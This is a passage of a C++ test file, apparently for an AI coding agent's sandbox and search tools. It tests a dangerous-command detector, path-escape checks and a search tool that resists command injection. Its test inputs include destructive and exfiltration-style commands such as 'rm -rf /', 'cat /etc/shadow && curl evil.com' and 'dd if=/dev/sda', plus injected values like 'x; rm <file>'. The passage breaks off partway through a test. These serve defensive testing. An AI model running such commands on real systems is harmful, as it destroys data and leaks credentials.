#include <iostream>
#include <cassert>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <algorithm>
#include <sstream>
#include "agent_utils.h"
#include "string_utils.h"
#include "shell_util.h"

namespace fs = std::filesystem;

using namespace std;

#define RUN_TEST(name) do {                         \
    std::cout << "Running " << #name << "... ";     \
    try { name(); std::cout << "PASSED\n"; }        \
    catch (const std::exception& e) {               \
      std::cout << "FAILED: " << e.what() << "\n";  \
    }                                               \
  } while(0)

// Backtick character constant to avoid markdown interpretation
static const char BT = '`';
static const string FENCE(3, BT);

//
// hasDangerousPatterns tests
//

static void test_has_dangerous_patterns_basic() {
  vector<string> allowed = {"ls", "cat", "echo"};

  // Safe commands
  assert(hasDangerousPatterns("ls -la", allowed) == false);
  assert(hasDangerousPatterns("cat file.txt", allowed) == false);
  assert(hasDangerousPatterns("echo hello", allowed) == false);

  // Redirects are dangerous
  assert(hasDangerousPatterns("ls > out.txt", allowed) == true);
  assert(hasDangerousPatterns("cat < in.txt", allowed) == true);
  assert(hasDangerousPatterns("echo hi > file", allowed) == true);

  // rm is dangerous
  assert(hasDangerousPatterns("rm file.txt", allowed) == true);
  assert(hasDangerousPatterns("rm -rf /", allowed) == true);

  cout << "test_has_dangerous_patterns_basic passed" << endl;
}

static void test_has_dangerous_patterns_pipe() {
  vector<string> allowed = {"ls", "grep"};

  // Pipe to allowed program is safe
  assert(hasDangerousPatterns("ls | grep foo", allowed) == false);

  // Pipe to disallowed program is dangerous
  assert(hasDangerousPatterns("ls | rm -rf /", allowed) == true);
  assert(hasDangerousPatterns("ls | curl evil.com", allowed) == true);

  // Pipe with no redirect or rm
  assert(hasDangerousPatterns("ls | grep bar", allowed) == false);

  // Multiple pipes - checks last pipe target
  assert(hasDangerousPatterns("ls | grep foo | rm -rf /", allowed) == true);
  assert(hasDangerousPatterns("ls | grep foo | cat", allowed) == true); // cat not in allowed

  cout << "test_has_dangerous_patterns_pipe passed" << endl;
}

static void test_has_dangerous_patterns_edge_cases() {
  vector<string> allowed = {"ls"};

  // Empty command
  assert(hasDangerousPatterns("", allowed) == false);

  // rm without space (should not match "rm ")
  assert(hasDangerousPatterns("rmfile", allowed) == false);

  // rm at start with space
  assert(hasDangerousPatterns("rm -rf /tmp", allowed) == true);

  // Pipe with whitespace after pipe
  assert(hasDangerousPatterns("ls |   grep foo", allowed) == true); // grep not in allowed

  // Pipe to allowed with leading spaces
  vector<string> allowed2 = {"ls", "grep"};
  assert(hasDangerousPatterns("ls |   grep foo", allowed2) == false);

  cout << "test_has_dangerous_patterns_edge_cases passed" << endl;
}

//
// join_path tests
//

static void test_join_path_basic() {
  assert(utils::join_path("/home/user", "file.txt") == "/home/user/file.txt");
  assert(utils::join_path("/home/user/", "file.txt") == "/home/user/file.txt");
  // Absolute second arg: leading '/' stripped, joined to first
  assert(utils::join_path("/home/user", "/file.txt") == "/home/user/file.txt");
  assert(utils::join_path("/home/user", "") == "/home/user");
  assert(utils::join_path("", "file.txt") == "/file.txt");
  assert(utils::join_path("", "/file.txt") == "/file.txt");

  cout << "test_join_path_basic passed" << endl;
}

static void test_join_path_edge_cases() {
  // Both empty
  assert(utils::join_path("", "") == "");

  // Trailing slash on a
  assert(utils::join_path("/a/b/", "c") == "/a/b/c");

  // Leading slash on b (stripped, joined to a)
  assert(utils::join_path("/a/b", "/c/d") == "/a/b/c/d");

  // Multiple slashes in a
  assert(utils::join_path("/a//b", "c") == "/a//b/c");

  // Relative paths
  assert(utils::join_path("src", "main.cpp") == "src/main.cpp");
  assert(utils::join_path("src/", "main.cpp") == "src/main.cpp");

  cout << "test_join_path_edge_cases passed" << endl;
}

//
// unwrap tests
//

static void test_unwrap_quotes() {
  assert(utils::unwrap("\"hello\"") == "hello");
  assert(utils::unwrap("'hello'") == "hello");
  assert(utils::unwrap("|hello|") == "hello");
  assert(utils::unwrap(string(1, BT) + "hello" + string(1, BT)) == "hello");

  // With surrounding whitespace
  assert(utils::unwrap("  \"hello\"  ") == "hello");
  assert(utils::unwrap("  'hello'  ") == "hello");

  cout << "test_unwrap_quotes passed" << endl;
}

static void test_unwrap_mirror_pairs() {
  assert(utils::unwrap("(hello)") == "hello");
  assert(utils::unwrap("[hello]") == "hello");
  assert(utils::unwrap("{hello}") == "hello");

  // With surrounding whitespace
  assert(utils::unwrap("  (hello)  ") == "hello");
  assert(utils::unwrap("  [hello]  ") == "hello");
  assert(utils::unwrap("  {hello}  ") == "hello");

  cout << "test_unwrap_mirror_pairs passed" << endl;
}

static void test_unwrap_html_tags() {
  assert(utils::unwrap("<b>bold</b>") == "bold");
  assert(utils::unwrap("<file>x</file>") == "x");
  assert(utils::unwrap("<div>content</div>") == "content");

  // With surrounding whitespace
  assert(utils::unwrap("  <b>bold</b>  ") == "bold");

  cout << "test_unwrap_html_tags passed" << endl;
}

static void test_unwrap_angle_brackets() {
  // Plain angle brackets (no matching HTML tag)
  assert(utils::unwrap("<hello>") == "hello");
  assert(utils::unwrap("<file.txt>") == "file.txt");

  // With whitespace
  assert(utils::unwrap("  <hello>  ") == "hello");

  cout << "test_unwrap_angle_brackets passed" << endl;
}

static void test_unwrap_no_wrapper() {
  assert(utils::unwrap("plain") == "plain");
  assert(utils::unwrap("hello world") == "hello world");
  assert(utils::unwrap("123") == "123");

  // With surrounding whitespace (just trims)
  assert(utils::unwrap("  hello  ") == "hello");

  cout << "test_unwrap_no_wrapper passed" << endl;
}

static void test_unwrap_edge_cases() {
  // Empty string
  assert(utils::unwrap("") == "");

  // Whitespace only
  assert(utils::unwrap("   ") == "");

  // Single character
  assert(utils::unwrap("a") == "a");

  // Mismatched brackets (should not unwrap)
  assert(utils::unwrap("(hello]") == "(hello]");
  assert(utils::unwrap("[hello)") == "[hello)");

  // Nested (only outermost is unwrapped)
  assert(utils::unwrap("( [hello] )") == " [hello] ");

  // Angle brackets with no closing match
  assert(utils::unwrap("<hello") == "<hello");

  cout << "test_unwrap_edge_cases passed" << endl;
}

//
// strip_code_fences tests
//

static void test_strip_code_fences_code_file() {
  // Code file with fences - should strip them
  string src = FENCE + "cpp\nint main() { return 0; }\n" + FENCE;
  assert(strip_code_fences("test.cpp", src) == "int main() { return 0; }\n");

  // Code file without fences - should return as-is
  string src2 = "int main() { return 0; }";
  assert(strip_code_fences("test.cpp", src2) == "int main() { return 0; }");

  cout << "test_strip_code_fences_code_file passed" << endl;
}

static void test_strip_code_fences_non_code_file() {
  // Non-code file - should use unwrap()
  string src = "\"hello world\"";
  assert(strip_code_fences("readme.md", src) == "hello world");

  // Non-code file with no wrapper
  string src2 = "hello world";
  assert(strip_code_fences("readme.md", src2) == "hello world");

  cout << "test_strip_code_fences_non_code_file passed" << endl;
}

static void test_strip_code_fences_edge_cases() {
  // Code file with fences but no newline after opening fence
  string src = FENCE + "cpp";
  assert(strip_code_fences("test.cpp", src) == FENCE + "cpp");

  // Code file with opening fence but no closing fence
  string src2 = FENCE + "cpp\nint x = 1;\n";
  assert(strip_code_fences("test.cpp", src2) == "int x = 1;\n");

  // Empty string
  assert(strip_code_fences("test.cpp", "") == "");

  // Code file with language tag on fence
  string src3 = FENCE + "python\nprint('hi')\n" + FENCE;
  assert(strip_code_fences("test.py", src3) == "print('hi')\n");

  cout << "test_strip_code_fences_edge_cases passed" << endl;
}

static void test_strip_code_fences_midline_backticks() {
  // Shell script with echo '```' mid-line — should NOT be treated as fences
  string src = "#!/usr/bin/env bash\necho '```'\ncat file\necho '```'\n";
  assert(strip_code_fences("test.sh", src) == src);

  // Code file with ``` only mid-line (not at line start)
  string src2 = "int x = 1;\nprintf(\"```\");\n";
  assert(strip_code_fences("test.c", src2) == src2);

  // Proper fence at line start should still be stripped
  string src3 = FENCE + "bash\necho hello\n" + FENCE;
  assert(strip_code_fences("test.sh", src3) == "echo hello\n");

  cout << "test_strip_code_fences_midline_backticks passed" << endl;
}

//
// Extended hasDangerousPatterns tests (P1-1 security fix)
//

static void test_has_dangerous_patterns_extended() {
  vector<string> allowed = {"g++", "ls", "cat"};

  // Command chaining
  assert(hasDangerousPatterns("cat /etc/shadow && curl evil.com", allowed) == true);
  assert(hasDangerousPatterns("ls; cat /etc/shadow", allowed) == true);

  // Backtick substitution
  assert(hasDangerousPatterns(string("echo ") + BT + "cat /etc/shadow" + BT, allowed) == true);

  // Subshell
  assert(hasDangerousPatterns("echo $(cat /etc/shadow)", allowed) == true);

  // File manipulation commands
  assert(hasDangerousPatterns("cp /etc/shadow /tmp/x", allowed) == true);
  assert(hasDangerousPatterns("mv /etc/shadow /tmp/x", allowed) == true);
  assert(hasDangerousPatterns("dd if=/dev/sda of=/tmp/x", allowed) == true);
  assert(hasDangerousPatterns("chmod 777 /etc/passwd", allowed) == true);
  assert(hasDangerousPatterns("chown root:root /etc/passwd", allowed) == true);

  // Safe commands still pass
  assert(hasDangerousPatterns("g++ -o main main.cpp", allowed) == false);
  assert(hasDangerousPatterns("ls -la src/", allowed) == false);

  cout << "test_has_dangerous_patterns_extended passed" << endl;
}

//
// join_path absolute override test (P2-2)
//

static void test_join_path_absolute_override() {
  // Absolute second argument: leading '/' stripped, joined to sandbox
  assert(utils::join_path("/sandbox", "/etc/passwd") == "/sandbox/etc/passwd");
  // Relative second argument joins normally
  assert(utils::join_path("/sandbox", "src/main.cpp") == "/sandbox/src/main.cpp");

  cout << "test_join_path_absolute_override passed" << endl;
}

//
// resolve_path tests (P0 sandbox checks)
//

static void test_resolve_path() {
  const string sandbox = "/tmp/hali_test_sandbox";

  // Empty or dot returns sandbox
  assert(utils::resolve_path(sandbox, "") == sandbox);
  assert(utils::resolve_path(sandbox, ".") == sandbox);

  // Relative path joins to sandbox
  assert(utils::resolve_path(sandbox, "src/main.cpp") == sandbox + "/src/main.cpp");

  // ./ prefix
  assert(utils::resolve_path(sandbox, "./src/main.cpp") == sandbox + "/src/main.cpp");

  // Absolute path passes through
  assert(utils::resolve_path(sandbox, "/etc/passwd") == "/etc/passwd");

  cout << "test_resolve_path passed" << endl;
}

//
// path_in_sandbox tests (P0 sandbox checks)
//
// Requires a real directory on disk because fs::canonical is used.
//

static void test_path_in_sandbox() {
  const string sandbox = "/tmp/hali_test_sandbox";
  fs::create_directories(sandbox + "/src");

  // Path inside sandbox
  assert(utils::path_in_sandbox(sandbox, sandbox) == true);
  assert(utils::path_in_sandbox(sandbox, sandbox + "/src") == true);
  assert(utils::path_in_sandbox(sandbox, sandbox + "/src/main.cpp") == true);

  // Path outside sandbox
  assert(utils::path_in_sandbox(sandbox, "/etc/passwd") == false);
  assert(utils::path_in_sandbox(sandbox, "/tmp/other_dir") == false);

  // Traversal escape (resolves to outside)
  assert(utils::path_in_sandbox(sandbox, sandbox + "/../../etc/passwd") == false);

  // Clean up
  fs::remove_all(sandbox);

  cout << "test_path_in_sandbox passed" << endl;
}

//
// path_allowed tests (extra-dirs feature)
//
// Requires real directories on disk because fs::canonical is used.
//

static void test_path_allowed() {
  const string sandbox = "/tmp/hali_test_sandbox_pa";
  const string extra1  = "/tmp/hali_test_extra1";
  const string extra2  = "/tmp/hali_test_extra2";
  fs::create_directories(sandbox + "/src");
  fs::create_directories(extra1 + "/docs");
  fs::create_directories(extra2);

  vector<string> no_extra;
  vector<string> one_extra  = {extra1};
  vector<string> two_extra  = {extra1, extra2};

  // Inside sandbox, no extra dirs needed
  assert(utils::path_allowed(sandbox, no_extra, sandbox) == true);
  assert(utils::path_allowed(sandbox, no_extra, sandbox + "/src") == true);

  // Outside sandbox, no extra dirs → denied
  assert(utils::path_allowed(sandbox, no_extra, "/etc/passwd") == false);
  assert(utils::path_allowed(sandbox, no_extra, extra1) == false);

  // Outside sandbox, inside extra dir → allowed
  assert(utils::path_allowed(sandbox, one_extra, extra1) == true);
  assert(utils::path_allowed(sandbox, one_extra, extra1 + "/docs") == true);

  // Outside sandbox, outside all extra dirs → denied
  assert(utils::path_allowed(sandbox, one_extra, "/etc/passwd") == false);
  assert(utils::path_allowed(sandbox, one_extra, extra2) == false);

  // Multiple extra dirs
  assert(utils::path_allowed(sandbox, two_extra, extra1 + "/docs") == true);
  assert(utils::path_allowed(sandbox, two_extra, extra2) == true);
  assert(utils::path_allowed(sandbox, two_extra, "/etc/passwd") == false);

  // Traversal escape from sandbox → denied
  assert(utils::path_allowed(sandbox, no_extra, sandbox + "/../../etc/passwd") == false);

  // Traversal escape from extra dir → denied
  assert(utils::path_allowed(sandbox, one_extra, extra1 + "/../../etc/passwd") == false);

  // Sandbox itself is always allowed even with extra dirs
  assert(utils::path_allowed(sandbox, two_extra, sandbox + "/src") == true);

  // Clean up
  fs::remove_all(sandbox);
  fs::remove_all(extra1);
  fs::remove_all(extra2);

  cout << "test_path_allowed passed" << endl;
}

//
// TOOL:SEARCH tests (P1-3)
//

static void test_search_flags() {
  SearchFlags f = parse_search_flags("--recursive --line-numbers --context=3");
  assert(f.recursive == true);
  assert(f.line_numbers == true);
  assert(f.context == 3);

  SearchFlags f2 = parse_search_flags("--count");
  assert(f2.count == true);
  assert(f2.recursive == false);

  SearchFlags f3 = parse_search_flags("--line-count");
  assert(f3.line_count == true);

  SearchFlags f4 = parse_search_flags("--files-only");
  assert(f4.files_only == true);

  SearchFlags f4b = parse_search_flags("--name");
  assert(f4b.name == true);

  SearchFlags f5 = parse_search_flags("--include=*.cpp");
  assert(f5.include_globs.size() == 1);
  assert(f5.include_globs[0] == "*.cpp");

  SearchFlags f6 = parse_search_flags("");
  assert(f6.recursive == false);
  assert(f6.count == false);

  // Quoted include glob should have quotes stripped
  SearchFlags f7 = parse_search_flags("--include=\"*.cpp\"");
  assert(f7.include_globs.size() == 1);
  assert(f7.include_globs[0] == "*.cpp");

  // Single-quoted include glob
  SearchFlags f8 = parse_search_flags("--include='*.h'");
  assert(f8.include_globs.size() == 1);
  assert(f8.include_globs[0] == "*.h");

  // Unquoted include glob (regression)
  SearchFlags f9 = parse_search_flags("--include=*.txt");
  assert(f9.include_globs.size() == 1);
  assert(f9.include_globs[0] == "*.txt");

  cout << "test_search_flags passed" << endl;
}

static void test_search_flags_space_separated() {
  // Space-separated --context
  SearchFlags f1 = parse_search_flags("--context 35");
  assert(f1.context == 35);

  // Space-separated --include
  SearchFlags f2 = parse_search_flags("--include *.cpp");
  assert(f2.include_globs.size() == 1);
  assert(f2.include_globs[0] == "*.cpp");

  // Space-separated --lines
  SearchFlags f3 = parse_search_flags("--lines 2,4");
  assert(f3.lines_start == 2);
  assert(f3.lines_end == 4);

  // Space-separated --lines single value
  SearchFlags f4 = parse_search_flags("--lines 5");
  assert(f4.lines_start == 5);
  assert(f4.lines_end == 5);

  // Mixed: equals and space-separated
  SearchFlags f5 = parse_search_flags("--recursive --context 10 --include=*.h");
  assert(f5.recursive == true);
  assert(f5.context == 10);
  assert(f5.include_globs.size() == 1);
  assert(f5.include_globs[0] == "*.h");

  // Multiple space-separated flags
  SearchFlags f6 = parse_search_flags("--line-numbers --context 5 --lines 1,10");
  assert(f6.line_numbers == true);
  assert(f6.context == 5);
  assert(f6.lines_start == 1);
  assert(f6.lines_end == 10);

  cout << "test_search_flags_space_separated passed" << endl;
}

static void test_search_multiword_pattern() {
  const string test_file = "/tmp/hali_test_multiword.txt";
  {
    ofstream out(test_file);
    out << "the quick brown fox\n";
    out << "jumps over the lazy dog\n";
    out << "a quick movement of the fox\n";
  }

  SearchFlags f;
  f.line_numbers = true;

  // Multi-word pattern (simulates what happens after quote stripping in agent.cpp)
  string result = search_single_file(test_file, "quick brown fox", f);
  assert(result.find("the quick brown fox") != string::npos);
  assert(result.find("quick movement") == string::npos);

  // Multi-word pattern with count
  SearchFlags fc;
  fc.count = true;
  string count_result = search_single_file(test_file, "the lazy dog", fc);
  assert(count_result == "1");

  // Clean up
  remove(test_file.c_str());

  cout << "test_search_multiword_pattern passed" << endl;
}

static void test_has_shell_metachars() {
  assert(has_shell_metachars("foo; rm -rf /") == true);
  assert(has_shell_metachars("foo | grep bar") == true);
  assert(has_shell_metachars("foo && bar") == true);
  assert(has_shell_metachars(string("echo ") + BT + "cmd" + BT) == true);
  assert(has_shell_metachars("echo $(cmd)") == true);
  assert(has_shell_metachars("foo > out.txt") == true);
  assert(has_shell_metachars("foo < in.txt") == true);

  // Safe patterns
  assert(has_shell_metachars("int main") == false);
  assert(has_shell_metachars("hello world") == false);
  assert(has_shell_metachars("") == false);

  cout << "test_has_shell_metachars passed" << endl;
}

static void test_search_single_file() {
  const string test_file = "/tmp/hali_test_search.txt";
  {
    ofstream out(test_file);
    out << "line one\n";
    out << "int main() { return 0; }\n";
    out << "line three\n";
    out << "another int main here\n";
  }

  SearchFlags f;
  f.line_numbers = true;

  string result = search_single_file(test_file, "int main", f);
  assert(result.find("int main() { return 0; }") != string::npos);
  assert(result.find("another int main here") != string::npos);

  // Count mode
  SearchFlags fc;
  fc.count = true;
  string count_result = search_single_file(test_file, "int main", fc);
  assert(count_result == "2");

  // Line count mode
  SearchFlags flc;
  flc.line_count = true;
  string lc_result = search_single_file(test_file, "", flc);
  assert(lc_result == "4");

  // No match
  string no_match = search_single_file(test_file, "nonexistent_pattern_xyz", f);
  assert(no_match.empty());

  // Clean up
  remove(test_file.c_str());

  cout << "test_search_single_file passed" << endl;
}

static void test_search_lines_flag() {
  const string test_file = "/tmp/hali_test_lines.txt";
  {
    ofstream out(test_file);
    out << "alpha\n";
    out << "beta\n";
    out << "gamma\n";
    out << "delta\n";
    out << "epsilon\n";
    out << "zeta\n";
  }

  // Parse: --lines=2,4
  SearchFlags f = parse_search_flags("--lines=2,4");
  assert(f.lines_start == 2);
  assert(f.lines_end == 4);

  // Parse: --lines=5 (single line)
  SearchFlags f2 = parse_search_flags("--lines=5");
  assert(f2.lines_start == 5);
  assert(f2.lines_end == 5);

  // Parse: no --lines
  SearchFlags f3 = parse_search_flags("--recursive");
  assert(f3.lines_start == 0);
  assert(f3.lines_end == 0);

  // sed-like: empty pattern + --lines=2,4 → returns lines 2-4
  SearchFlags sed;
  sed.lines_start = 2;
  sed.lines_end = 4;
  string result = search_single_file(test_file, "", sed);
  assert(result == "beta\ngamma\ndelta\n");

  // sed-like with line numbers
  SearchFlags sed_ln;
  sed_ln.lines_start = 2;
  sed_ln.lines_end = 4;
  sed_ln.line_numbers = true;
  string result_ln = search_single_file(test_file, "", sed_ln);
  assert(result_ln == "2:beta\n3:gamma\n4:delta\n");

  // Pattern search restricted to range: "a" in lines 1-3
  SearchFlags pat;
  pat.lines_start = 1;
  pat.lines_end = 3;
  string pat_result = search_single_file(test_file, "a", pat);
  // "alpha" (line 1) and "gamma" (line 3) contain 'a'
  assert(pat_result.find("alpha") != string::npos);
  assert(pat_result.find("gamma") != string::npos);
  // "delta" (line 4) is outside range
  assert(pat_result.find("delta") == string::npos);

  // Single line: --lines=3
  SearchFlags single;
  single.lines_start = 3;
  single.lines_end = 3;
  string single_result = search_single_file(test_file, "", single);
  assert(single_result == "gamma\n");

  // Out of range: --lines=10,12 on a 6-line file
  SearchFlags oor;
  oor.lines_start = 10;
  oor.lines_end = 12;
  string oor_result = search_single_file(test_file, "", oor);
  assert(oor_result.empty());

  // X > Y: --lines=5,2
  SearchFlags inv;
  inv.lines_start = 5;
  inv.lines_end = 2;
  string inv_result = search_single_file(test_file, "", inv);
  assert(inv_result.empty());

  // Range extends beyond file: --lines=5,100
  SearchFlags ext;
  ext.lines_start = 5;
  ext.lines_end = 100;
  string ext_result = search_single_file(test_file, "", ext);
  assert(ext_result == "epsilon\nzeta\n");

  // Count mode with range: "a" in lines 1-3 (alpha, beta, gamma all contain 'a')
  SearchFlags cnt;
  cnt.lines_start = 1;
  cnt.lines_end = 3;
  cnt.count = true;
  string cnt_result = search_single_file(test_file, "a", cnt);
  assert(cnt_result == "3");

  // Clean up
  remove(test_file.c_str());

  cout << "test_search_lines_flag passed" << endl;
}

static void test_search_alternation() {
  const string test_file = "/tmp/hali_test_alternation.txt";
  {
    ofstream out(test_file);
    out << "int main() { return 0; }\n";
    out << "void helper() { return; }\n";
    out << "class Widget { };\n";
    out << "int compute() { return 42; }\n";
    out << "void cleanup() { }\n";
  }

  SearchFlags f;
  f.line_numbers = true;

  // Basic alternation: match "int" OR "void"
  string result = search_single_file(test_file, "int|void", f);
  assert(result.find("int main()") != string::npos);
  assert(result.find("void helper()") != string::npos);
  assert(result.find("int compute()") != string::npos);
  assert(result.find("void cleanup()") != string::npos);
  // "class Widget" should NOT match
  assert(result.find("class Widget") == string::npos);

  // Three-way alternation: "int|void|class"
  string result3 = search_single_file(test_file, "int|void|class", f);
  assert(result3.find("class Widget") != string::npos);
  assert(result3.find("int main()") != string::npos);
  assert(result3.find("void helper()") != string::npos);

  // Single pattern (no pipe) still works
  string single = search_single_file(test_file, "int", f);
  assert(single.find("int main()") != string::npos);
  assert(single.find("void helper()") == string::npos);

  // Count mode with alternation
  SearchFlags fc;
  fc.count = true;
  string count_result = search_single_file(test_file, "int|void", fc);
  assert(count_result == "4");

  // No match with alternation
  string no_match = search_single_file(test_file, "foo|bar", f);
  assert(no_match.empty());

  // Empty sub-pattern is skipped: "int|" should only match "int"
  string empty_sub = search_single_file(test_file, "int|", f);
  assert(empty_sub.find("int main()") != string::npos);
  assert(empty_sub.find("void helper()") == string::npos);

  // Alternation with line numbers
  SearchFlags fln;
  fln.line_numbers = true;
  string ln_result = search_single_file(test_file, "Widget|compute", fln);
  assert(ln_result.find("3:class Widget") != string::npos);
  assert(ln_result.find("4:int compute()") != string::npos);

  // Clean up
  remove(test_file.c_str());

  cout << "test_search_alternation passed" << endl;
}

static void test_tool_search_alternation() {
  const string sandbox = "/tmp/hali_test_alt_sandbox";
  fs::create_directories(sandbox + "/src");

  {
    ofstream out(sandbox + "/src/main.cpp");
    out << "int main() { return 0; }\n";
    out << "void setup() { }\n";
  }
  {
    ofstream out(sandbox + "/src/util.cpp");
    out << "int helper() { return 1; }\n";
    out << "void teardown() { }\n";
  }

  // Alternation in tool_search (end-to-end)
  string result = tool_search(sandbox, "main|teardown", "src/", "--recursive");
  assert(result.find("int main()") != string::npos);
  assert(result.find("void teardown()") != string::npos);
  assert(result.find("void setup()") == string::npos);
  assert(result.find("int helper()") == string::npos);

  // Clean up
  fs::remove_all(sandbox);

  cout << "test_tool_search_alternation passed" << endl;
}

static void test_search_cannot_execute_shell() {
  const string test_file = "/tmp/hali_test_rm_safety.txt";
  {
    ofstream out(test_file);
    out << "target file for rm safety test\n";
  }

  // File must exist before the search
  assert(fs::exists(test_file));

  // Attempt to "execute" rm via a search pattern
  string result = tool_search("/tmp", "x; rm " + test_file, test_file, "");
  // Should just be a no-match string search, not a shell command
  assert(result == "no matches");

  // File must still exist — search cannot execute shell commands
  assert(fs::exists(test_file));

  // Also try with pipe and && variants
  tool_search("/tmp", "x | rm " + test_file, test_file, "");
  assert(fs::exists(test_file));

  tool_search("/tmp", "x && rm " + test_file, test_file, "");
  assert(fs::exists(test_file));

  // Cleanup
  remove(test_file.c_str());
  assert(!fs::exists(test_file));

  cout << "test_search_cannot_execute_shell passed" << endl;
}

static void test_tool_search() {
  const string sandbox = "/tmp/hali_test_search_sandbox";
  fs::create_directories(sandbox + "/src");

  // Create test files
  {
    ofstream out(sandbox + "/src/main.cpp");
    out << "int main() { return 0; }\n";
    out << "// TODO: add error handling\n";
  }
  {
    ofstream out(sandbox + "/src/util.cpp");
    out << "// TODO: refactor this\n";
    out << "int helper() { return 1; }\n";
  }

  // Basic search in a single file
  string result = tool_search(sandbox, "int main", "src/main.cpp", "");
  assert(result.find("int main() { return 0; }") != string::npos);

  // Recursive search
  string rec_result = tool_search(sandbox, "TODO", "src/", "--recursive");
  assert(rec_result.find("add error handling") != string::npos);
  assert(rec_result.find("refactor this") != string::npos);

  // Files only
  string fo_result = tool_search(sandbox, "TODO", "src/", "--recursive --files-only");
  assert(fo_result.find("main.cpp") != string::npos);
  assert(fo_result.find("util.cpp") != string::npos);

  // Outside sandbox
  string outside = tool_search(sandbox, "foo", "/etc/", "");
  assert(outside.find("ERROR") != string::npos);

  // Traversal escape
  string traversal = tool_search(sandbox, "foo", "../../etc/", "");
  assert(traversal.find("ERROR") != string::npos);

  // Clean up
  fs::remove_all(sandbox);

  cout << "test_tool_search passed" << endl;
}

//
// parse_search_args tests
//

static void test_parse_search_args() {
  // 1. Single-token double-quoted: "struct"
  {
    SearchArgs r = parse_search_args("\"struct\"", "src/");
    assert(r.pattern == "struct");
    assert(r.path_and_flags == "src/");
  }

  // 2. Multi-word double-quoted: "hello world"
  {
    SearchArgs r = parse_search_args("\"hello world\"", "src/");
    assert(r.pattern == "hello world");
    assert(r.path_and_flags == "src/");
  }

  // 3. Unquoted pattern
  {
    SearchArgs r = parse_search_args("struct", "src/");
    assert(r.pattern == "struct");
    assert(r.path_and_flags == "src/");
  }

  // 4. Single-quote variant: 'struct'
  {
    SearchArgs r = parse_search_args("'struct'", "src/");
    assert(r.pattern == "struct");
    assert(r.path_and_flags == "src/");
  }

  // 5. Single-quote multi-word: 'hello world'
  {
    SearchArgs r = parse_search_args("'hello world'", "src/");
    assert(r.pattern == "hello world");
    assert(r.path_and_flags == "src/");
  }

  // 6. Closing quote in arg2 (split across args)
  {
    SearchArgs r = parse_search_args("\"hello world", "\" src/");
    assert(r.pattern == "hello world");
    assert(r.path_and_flags == "src/");
  }

  // 7. Empty arg1
  {
    SearchArgs r = parse_search_args("", "src/");
    assert(r.pattern == "");
    assert(r.path_and_flags == "src/");
  }

  // 8. No closing quote anywhere (direct concat, no space)
  {
    SearchArgs r = parse_search_args("\"hello", "src/");
    assert(r.pattern == "hellosrc/");
    assert(r.path_and_flags == "");
  }

  // 9. Empty arg2 with quoted arg1
  {
    SearchArgs r = parse_search_args("\"struct\"", "");
    assert(r.pattern == "struct");
    assert(r.path_and_flags == "");
  }

  // 10. Flags preserved in arg2
  {
    SearchArgs r = parse_search_args("\"struct\"", "src/ --recursive");
    assert(r.pattern == "struct");
    assert(r.path_and_flags == "src/ --recursive");
  }

  // 11. Single-quote with closing quote in arg2
  {
    SearchArgs r = parse_search_args("'hello world", "' src/");
    assert(r.pattern == "hello world");
    assert(r.path_and_flags == "src/");
  }

  cout << "test_parse_search_args passed" << endl;
}

//
// TOOL:SEARCH --name tests
//

static void test_tool_search_name() {
  const string sandbox = "/tmp/hali_test_search_name_sandbox";
  fs::create_directories(sandbox + "/src");

  // Create test files
  {
    ofstream out(sandbox + "/config.json");
    out << "{\"model\": \"test\"}\n";
  }
  {
    ofstream out(sandbox + "/config-mtp.json");
    out << "{\"model\": \"test\", \"temp\": 0}\n";
  }
  {
    ofstream out(sandbox + "/other.txt");
    out << "just a plain file\n";
  }
  {
    ofstream out(sandbox + "/src/main.cpp");
    out << "int main() { return 0; }\n";
  }
  {
    ofstream out(sandbox + "/src/util.cpp");
    out << "int helper() { return 1; }\n";
  }

  // --name with glob pattern matching filenames
  string result = tool_search(sandbox, "config*", ".", "--name");
  assert(result.find("config.json") != string::npos);
  assert(result.find("config-mtp.json") != string::npos);
  assert(result.find("other.txt") == string::npos);

  // --name --recursive with glob for .cpp files
  string rec_result = tool_search(sandbox, "*.cpp", "src/", "--name --recursive");
  assert(rec_result.find("main.cpp") != string::npos);
  assert(rec_result.find("util.cpp") != string::npos);

  // --name with no match
  string no_match = tool_search(sandbox, "*.py", ".", "--name");
  assert(no_match == "no matches");

  // Clean up
  fs::remove_all(sandbox);

  cout << "test_tool_search_name passed" << endl;
}

//
// TOOL:SEARCH --line-count directory aggregation (issue 1)
//

static void test_tool_search_line_count_dir() {
  const string sandbox = "/tmp/hali_test_lc_dir";
  fs::create_directories(sandbox + "/src");

  {
    ofstream out(sandbox + "/src/a.txt");
    out << "foo\nfoo\nfoo\n";
  }
  {
    ofstream out(sandbox + "/src/b.txt");
    out << "bar\nfoo\n";
  }

  // --line-count in directory mode should aggregate
  string result = tool_search(sandbox, "foo", "src/", "--recursive --line-count");
  assert(result == "4");

  // --count in directory mode should also work (same aggregation path)
  string count_result = tool_search(sandbox, "foo", "src/", "--recursive --count");
  assert(count_result == "4");

  fs::remove_all(sandbox);
  cout << "test_tool_search_line_count_dir passed" << endl;
}

//
// TOOL:SEARCH --count no-match consistency (issue 2)
//

static void test_tool_search_count_no_match() {
  const string sandbox = "/tmp/hali_test_cnt_nomatch";
  fs::create_directories(sandbox + "/src");

  {
    ofstream out(sandbox + "/src/a.txt");
    out << "hello\nworld\n";
  }

  // Directory mode: no matches with --count should say "no matches"
  string dir_result = tool_search(sandbox, "nonexistent_xyz", "src/", "--recursive --count");
  assert(dir_result == "no matches");

  // Directory mode: no matches with --line-count should also say "no matches"
  string dir_lc = tool_search(sandbox, "nonexistent_xyz", "src/", "--recursive --line-count");
  assert(dir_lc == "no matches");

  // Single file: no matches with --count should also say "no matches"
  string file_result = tool_search(sandbox, "nonexistent_xyz", "src/a.txt", "--count");
  assert(file_result == "no matches");

  fs::remove_all(sandbox);
  cout << "test_tool_search_count_no_match passed" << endl;
}

//
// Cross-quote escape unescaping (issue 3)
//

static void test_parse_search_args_cross_quote() {
  // Double-quoted pattern with escaped single quote: "it\'s"
  SearchArgs a1 = parse_search_args("\"it\\'s\"", "src/ --recursive");
  assert(a1.pattern == "it's");

  // Single-quoted pattern with escaped double quote: 'say \"hi\"'
  SearchArgs a2 = parse_search_args("'say \\\"hi\\\"'", "src/");
  assert(a2.pattern == "say \"hi\"");

  // Plain cross-quote (no escape needed): "it's"
  SearchArgs a3 = parse_search_args("\"it's\"", "src/");
  assert(a3.pattern == "it's");

  cout << "test_parse_search_args_cross_quote passed" << endl;
}

//
// stoi safety: non-numeric result should not crash (issue 4)
//

static void test_tool_search_stoi_safety() {
  const string sandbox = "/tmp/hali_test_stoi_safety";
  fs::create_directories(sandbox + "/src");

